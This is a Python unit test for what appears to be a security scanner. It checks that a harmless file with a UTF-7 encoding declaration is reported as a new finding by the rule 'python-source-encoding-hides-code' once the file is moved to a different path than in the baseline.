def test_encoding_finding_with_another_path_is_new_as_other_rules(tmp_path):
    """The same bytes under another path are new, as other rules do."""
    base = str(tmp_path / "base")
    head = str(tmp_path / "head")
    os.makedirs(base)
    os.makedirs(head)
    body = "# coding: utf-7\nx = 1\n"
    _write(base, "old.py", body)
    _write(head, "moved.py", body)
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH",
                "--format", "json", engines="aisec")
    doc = _json(proc)
    found = [f for f in doc.get("findings") or []
             if f.get("rule_id") == "python-source-encoding-hides-code"]
    assert found, doc
    assert found[0]["baseline_state"] == "new", doc
    assert proc.returncode == 1, (proc.returncode, proc.stderr, doc)

